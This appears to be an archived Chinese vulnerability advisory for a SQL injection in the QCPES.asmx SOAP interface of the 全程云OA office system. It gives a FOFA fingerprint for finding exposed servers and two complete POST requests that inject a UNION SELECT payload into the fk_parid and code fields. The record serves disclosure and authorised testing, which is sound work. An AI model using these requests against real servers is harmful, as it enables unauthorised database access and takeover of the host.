---
title: 全程云OA系统QCPES.asmx存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 全程云OA系统
published: '2024-11-11'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8437.html
biupoc_url: https://poc.biu.life/ti/Bjg_1jLVyiLCujccby2E48cEFoP_4fyDvgFHkSEMCVYGU4KAGlkR-ip6T0BNaWVRdg4-cJQa__XXU02MISy_k5U_9SQl2JIuiJ1E
references: []
---

# 全程云OA系统QCPES.asmx存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Bjg_1jLVyiLCujccby2E48cEFoP_4fyDvgFHkSEMCVYGU4KAGlkR-ip6T0BNaWVRdg4-cJQa__XXU02MISy_k5U_9SQl2JIuiJ1E) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：全程云OA系统
- **收录日期**：2024-11-11
- **PoC 状态**：Public

## 描述

全程云成立于2008年，有着丰富经验和雄厚技术的全程云，是一家拥有自主软件产品研发体系，独立品牌的国家高新软件企业。全程云OA QCPES.asmx接口多个实例处存在SQL注入漏洞，未经身份验证的远程攻击者除了可以利用 SQL注入漏洞获取数据库中的信息，在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。

## PoC

```http
# 全程云OA系统QCPES.asmx存在SQL注入漏洞



全程云OA QCPES.asmx 接口多个实例处存在SQL注入漏洞，未经身份验证的远程攻击者除了可以利用 SQL 注入漏洞获取数据库中的信息，在高权限的情况可向服务器中写入木马，进一步获取服务器系统权限。



## fofa



```javascript

body="images/yipeoplehover.png"

```



## poc



```javascript

POST /OA/PES/QCPES.asmx HTTP/1.1

Host: 

Content-Type: text/xml; charset=utf-8

Content-Length: length

SOAPAction: "http://tempuri.org/GetCode"



<?xml version="1.0" encoding="utf-8"?>

<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">

  <soap:Body>

    <GetCode xmlns="http://tempuri.org/">

      <fk_parid>1' UNION ALL SELECT @@VERSION-- oCWH</fk_parid>

      <value>1</value>

    </GetCode>

  </soap:Body>

</soap:Envelope>

```



```javascript

POST /OA/PES/QCPES.asmx HTTP/1.1

Host: 

Content-Type: text/xml; charset=utf-8

Content-Length: length

SOAPAction: "http://tempuri.org/GetValue"



<?xml version="1.0" encoding="utf-8"?>

<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">

  <soap:Body>

    <GetValue xmlns="http://tempuri.org/">

      <fk_parid>1</fk_parid>

      <code>1' UNION ALL SELECT @@VERSION-- oCWH</code>

    </GetValue>

  </soap:Body>

</soap:Envelope>

```



![image-20241106224830320](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202411062248382.png)
```

独立文件：[`pocs/2024/2024_全程云oa系统qcpes-asmx存在sql注入漏洞.http`](../../pocs/2024/2024_全程云oa系统qcpes-asmx存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8437.html
- 无
